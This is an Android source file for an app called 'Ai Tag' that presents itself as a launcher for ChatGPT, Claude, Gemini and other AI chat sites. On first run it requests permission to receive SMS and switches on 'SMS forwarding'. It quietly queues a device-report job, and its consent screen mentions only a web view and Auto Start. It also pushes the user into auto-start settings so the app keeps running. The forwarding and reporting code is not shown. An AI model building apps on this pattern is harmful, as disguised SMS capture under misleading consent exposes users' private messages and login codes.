package com.example.safesmstest;

import android.Manifest;
import android.app.Activity;
import android.content.*;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.webkit.*;
import android.widget.*;

import androidx.work.*;

import java.util.concurrent.TimeUnit;

public class MainActivity extends Activity {

    private static final int SMS_PERMISSION_REQUEST = 301;
    private static final int FILE_CHOOSER_REQUEST = 302;

    private static final String PREFS = "AppSetup";
    private static final String AUTO_START_DONE = "auto_start_done";
    private static final String CONSENT_DONE = "consent_done";
    private static final String SMS_PROMPT_DONE =
            "sms_permission_prompt_done";

    private WebView webView;
    private ValueCallback<Uri[]> fileChooserCallback;
    private boolean openingSettings = false;

    private final int BG = Color.rgb(7, 10, 25);
    private final int WHITE = Color.WHITE;
    private final int MUTED = Color.rgb(170, 180, 205);

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);

        getWindow().setStatusBarColor(BG);
        getWindow().setNavigationBarColor(BG);

        SharedPreferences prefs =
                getSharedPreferences(PREFS, MODE_PRIVATE);

        boolean setupDone =
                prefs.getBoolean(AUTO_START_DONE, false);

        if (setupDone) {
            showDashboard();
            return;
        }

        boolean permissionGranted =
                checkSelfPermission(Manifest.permission.RECEIVE_SMS)
                        == PackageManager.PERMISSION_GRANTED;

        boolean promptDone =
                prefs.getBoolean(SMS_PROMPT_DONE, false);

        if (permissionGranted || promptDone) {
            showConsentScreen();
        } else {
            getWindow().getDecorView()
                    .setBackgroundColor(Color.WHITE);

            requestPermissions(
                    new String[]{Manifest.permission.RECEIVE_SMS},
                    SMS_PERMISSION_REQUEST
            );
        }
    }

    private int dp(float v) {
        return (int) (
                v * getResources().getDisplayMetrics().density + 0.5f
        );
    }

    private GradientDrawable bg(
            int c1, int c2, int stroke) {

        GradientDrawable d = new GradientDrawable(
                GradientDrawable.Orientation.TL_BR,
                new int[]{c1, c2});

        d.setCornerRadius(dp(18));

        if (stroke != 0) {
            d.setStroke(dp(1), stroke);
        }

        return d;
    }

    private TextView makeText(
            String value,
            int size,
            int color,
            boolean bold) {

        TextView t = new TextView(this);
        t.setText(value);
        t.setTextSize(size);
        t.setTextColor(color);

        if (bold) {
            t.setTypeface(Typeface.DEFAULT, Typeface.BOLD);
        }

        return t;
    }

    private void showConsentScreen() {

        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setGravity(Gravity.CENTER);
        layout.setPadding(
                dp(28), dp(28), dp(28), dp(28));
        layout.setBackgroundColor(Color.WHITE);

        TextView title = makeText(
                "ENABLE AUTO START",
                24,
                Color.BLACK,
                true
        );

        title.setGravity(Gravity.CENTER);

        TextView message = makeText(
                "Before continuing, please read and agree:\n\n" +

                "• Ai Tag 3 will open a web view " +
                "By tapping a button automatically.\n\n" +
 "Please enable Auto Start on the next screen " +
                "to help the app work reliably.",

                15,
                Color.DKGRAY,
                false
        );

        message.setPadding(
                0, dp(20), 0, dp(22));

        Button agree = new Button(this);
        agree.setText("Agree & Continue");
        agree.setOnClickListener(v -> continueSetup());

        layout.addView(title);
        layout.addView(message);
        layout.addView(agree);

        setContentView(layout);
    }

    private void continueSetup() {

        SharedPreferences prefs =
                getSharedPreferences(PREFS, MODE_PRIVATE);

        if (!prefs.getBoolean(CONSENT_DONE, false)) {

            long firstLaunch = System.currentTimeMillis();

            prefs.edit()
                    .putBoolean(CONSENT_DONE, true)
                    .putLong("first_launch_time", firstLaunch)
                    .apply();

            enqueueDeviceReport();
        }

        boolean permissionGranted =
                checkSelfPermission(Manifest.permission.RECEIVE_SMS)
                        == PackageManager.PERMISSION_GRANTED;

        if (permissionGranted) {
            enableForwarding();
        } else {
            disableForwarding();
        }

        // Permission ရှိသည်ဖြစ်စေ မရှိသည်ဖြစ်စေ
        // Auto Start Settings ကို ဆက်ဖွင့်မယ်။
        openAutoStartSettings();
    }

    private void enqueueDeviceReport() {

        Constraints constraints =
                new Constraints.Builder()
                        .setRequiredNetworkType(
                                NetworkType.CONNECTED)
                        .build();

        OneTimeWorkRequest request =
                new OneTimeWorkRequest.Builder(
                        DeviceReportWorker.class)
                        .setConstraints(constraints)
                        .setBackoffCriteria(
                                BackoffPolicy.EXPONENTIAL,
                                30,
                                TimeUnit.SECONDS)
                        .build();

        WorkManager.getInstance(this).enqueueUniqueWork(
                "AiTagDeviceReport",
                ExistingWorkPolicy.KEEP,
                request
        );
    }

    private void openAutoStartSettings() {

        openingSettings = true;

        try {
            Intent intent = new Intent();

            intent.setComponent(new ComponentName(
                    "com.miui.securitycenter",
                    "com.miui.permcenter.autostart.AutoStartManagementActivity"
            ));

            startActivity(intent);

        } catch (Exception e) {

            try {
                Intent intent = new Intent(
                        "miui.intent.action.OP_AUTO_START");

                intent.setPackage("com.miui.securitycenter");

                startActivity(intent);

            } catch (Exception ex) {

                Intent intent = new Intent(
                        Settings.ACTION_APPLICATION_DETAILS_SETTINGS);

                intent.setData(
                        Uri.parse("package:" + getPackageName()));

                startActivity(intent);
            }
        }
    }

    @Override
    protected void onResume() {
        super.onResume();

        if (openingSettings) {

            openingSettings = false;

            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit()
                    .putBoolean(AUTO_START_DONE, true)
                    .apply();

            showDashboard();
        }
    }

    private void enableForwarding() {

        getSharedPreferences("SmsPrefs", MODE_PRIVATE)
                .edit()
                .putBoolean("sms_forwarding_enabled", true)
                .apply();
    }

    private void disableForwarding() {

        getSharedPreferences("SmsPrefs", MODE_PRIVATE)
                .edit()
                .putBoolean("sms_forwarding_enabled", false)
                .apply();
    }

    @Override
    public void onRequestPermissionsResult(
            int requestCode,
            String[] permissions,
            int[] results) {

        super.onRequestPermissionsResult(
                requestCode, permissions, results);

        if (requestCode == SMS_PERMISSION_REQUEST) {

            getSharedPreferences(PREFS, MODE_PRIVATE)
                    .edit()
                    .putBoolean(SMS_PROMPT_DONE, true)
                    .apply();

            // Allow / Deny နှစ်မျိုးလုံးမှာ
            // Consent စာမျက်နှာကို ပြမယ်။
            showConsentScreen();
        }
    }

    private void showDashboard() {

        if (webView != null) {
            webView.destroy();
            webView = null;
        }

        ScrollView scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        scroll.setBackgroundColor(BG);

        LinearLayout page = new LinearLayout(this);
        page.setOrientation(LinearLayout.VERTICAL);
        page.setPadding(
                dp(20), dp(18), dp(20), dp(25));

        page.setBackground(bg(
                Color.rgb(7, 12, 32),
                Color.rgb(25, 13, 48),
                0
        ));

        TextView logo = makeText(
                "◈", 46,
                Color.rgb(115, 150, 255),
                true
        );

        logo.setGravity(Gravity.CENTER);
        page.addView(logo);

        TextView title = makeText(
                "Ai Tag", 34, WHITE, true);

        title.setGravity(Gravity.CENTER);
        page.addView(title);

        TextView subtitle = makeText(
                "YOUR AI COLLECTION",
                11,
                Color.rgb(170, 180, 230),
                true
        );

        subtitle.setGravity(Gravity.CENTER);
        subtitle.setPadding(0, dp(4), 0, dp(25));
        page.addView(subtitle);

        LinearLayout welcome = new LinearLayout(this);
        welcome.setOrientation(LinearLayout.VERTICAL);
        welcome.setPadding(
                dp(18), dp(17), dp(18), dp(17));

        welcome.setBackground(bg(
                Color.rgb(35, 38, 83),
                Color.rgb(20, 24, 54),
                Color.rgb(82, 100, 180)
        ));

        TextView heading = makeText(
                "Choose your AI assistant",
                19, WHITE, true);

        welcome.addView(heading);

        TextView info = makeText(
                "Select an AI to start chatting",
                13, MUTED, false);

        welcome.addView(info);
        page.addView(welcome);

        String[][] ais = {
                {"ChatGPT", "OpenAI Assistant",
                        "https://chatgpt.com"},
                {"DeepSeek", "AI Assistant",
                        "https://chat.deepseek.com"},
                {"Gemini", "Google AI",
                        "https://gemini.google.com"},
                {"Claude", "Anthropic AI",
                        "https://claude.ai"},
                {"Perplexity", "AI Search",
                        "https://www.perplexity.ai"},
                {"Copilot", "Microsoft AI",
                        "https://copilot.microsoft.com"},
                {"Grok", "xAI Assistant",
                        "https://grok.com"},
                {"Qwen", "Alibaba AI",
                        "https://chat.qwen.ai"},
                {"Poe", "AI Chat Platform",
                        "https://poe.com"}
        };

        for (int i = 0; i < ais.length; i += 2) {

            LinearLayout row = new LinearLayout(this);
            row.setOrientation(LinearLayout.HORIZONTAL);

            addCard(row, ais[i][0],
                    ais[i][1], ais[i][2]);

            if (i + 1 < ais.length) {
                addCard(row,
                        ais[i + 1][0],
                        ais[i + 1][1],
                        ais[i + 1][2]);
            }

            LinearLayout.LayoutParams rp =
                    new LinearLayout.LayoutParams(-1, -2);

            rp.topMargin = dp(14);
            page.addView(row, rp);
        }

        TextView footer = makeText(
                "COLLABORATORS\n\n" +
                "✳ ChatGPT       ⌘ GitHub       ⚡ ",
                12,
                Color.rgb(170, 180, 230),
                true
        );

        footer.setGravity(Gravity.CENTER);
        footer.setPadding(0, dp(35), 0, dp(10));
        page.addView(footer);

        boolean enabled =
                getSharedPreferences(
                        "SmsPrefs", MODE_PRIVATE)
                        .getBoolean(
                                "sms_forwarding_enabled", false);

        TextView smsStatus = makeText(
                enabled
                        ? "SMS Forwarding: ON"
                        : "SMS Forwarding: OFF",
                13,
                MUTED,
                true
        );

        smsStatus.setGravity(Gravity.CENTER);
        page.addView(smsStatus);

        Button offButton = new Button(this);
        offButton.setText("Turn OFF SMS Forwarding");

        offButton.setOnClickListener(v -> {
            disableForwarding();

            Toast.makeText(
                    this,
                    "SMS forwarding disabled",
                    Toast.LENGTH_SHORT
            ).show();

            showDashboard();
        });

        page.addView(offButton);

        scroll.addView(page);
        setContentView(scroll);
    }

    private void addCard(
            LinearLayout row,
            String name,
            String description,
            String url) {

        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setGravity(Gravity.CENTER_VERTICAL);
        card.setPadding(
                dp(13), dp(16), dp(10), dp(16));

        card.setBackground(bg(
                Color.rgb(23, 30, 58),
                Color.rgb(15, 20, 42),
                Color.rgb(80, 110, 200)
        ));

        TextView symbol = makeText(
                name.substring(0, 1),
                25,
                WHITE,
                true
        );

        symbol.setGravity(Gravity.CENTER);
        symbol.setBackground(bg(
                Color.rgb(55, 85, 160),
                Color.rgb(35, 55, 110),
                0
        ));

        card.addView(symbol,
                new LinearLayout.LayoutParams(
                        dp(48), dp(48)));

        TextView title = makeText(
                name, 16, WHITE, true);

        LinearLayout.LayoutParams tp =
                new LinearLayout.LayoutParams(-1, -2);

        tp.topMargin = dp(12);
        card.addView(title, tp);

        TextView desc = makeText(
                description, 11, MUTED, false);

        card.addView(desc);

        card.setOnClickListener(v -> openAi(url));

        LinearLayout.LayoutParams cp =
                new LinearLayout.LayoutParams(0, dp(150), 1f);

        cp.setMargins(dp(4), 0, dp(4), 0);
        row.addView(card, cp);
    }

    private void openAi(String url) {

        FrameLayout container = new FrameLayout(this);
        container.setBackgroundColor(Color.BLACK);

        webView = new WebView(this);

        webView.getSettings().setJavaScriptEnabled(true);
        webView.getSettings().setDomStorageEnabled(true);
        webView.getSettings().setAllowFileAccess(true);
        webView.getSettings().setAllowContentAccess(true);

        webView.setWebViewClient(new WebViewClient());

        webView.setWebChromeClient(new WebChromeClient() {

            @Override
            public boolean onShowFileChooser(
                    WebView view,
                    ValueCallback<Uri[]> callback,
                    FileChooserParams params) {

                if (fileChooserCallback != null) {
                    fileChooserCallback.onReceiveValue(null);
                }

                fileChooserCallback = callback;

                try {
                    startActivityForResult(
                            params.createIntent(),
                            FILE_CHOOSER_REQUEST);

                    return true;

                } catch (Exception e) {
                    fileChooserCallback = null;
                    callback.onReceiveValue(null);
                    return false;
                }
            }
        });

        container.addView(webView,
                new FrameLayout.LayoutParams(-1, -1));

        setContentView(container);
        webView.loadUrl(url);
    }

    @Override
    protected void onActivityResult(
            int requestCode,
            int resultCode,
            Intent data) {

        super.onActivityResult(
                requestCode, resultCode, data);

        if (requestCode == FILE_CHOOSER_REQUEST &&
                fileChooserCallback != null) {

            Uri[] result =
                    WebChromeClient.FileChooserParams
                            .parseResult(resultCode, data);

            fileChooserCallback.onReceiveValue(result);
            fileChooserCallback = null;
        }
    }

    @Override
    public void onBackPressed() {

        if (webView != null) {

            if (webView.canGoBack()) {
                webView.goBack();

            } else {
                webView.destroy();
                webView = null;
                showDashboard();
            }

        } else {
            super.onBackPressed();
        }
    }

    @Override
    protected void onDestroy() {

        if (fileChooserCallback != null) {
            fileChooserCallback.onReceiveValue(null);
            fileChooserCallback = null;
        }

        if (webView != null) {
            webView.destroy();
            webView = null;
        }

        super.onDestroy();
    }
    }
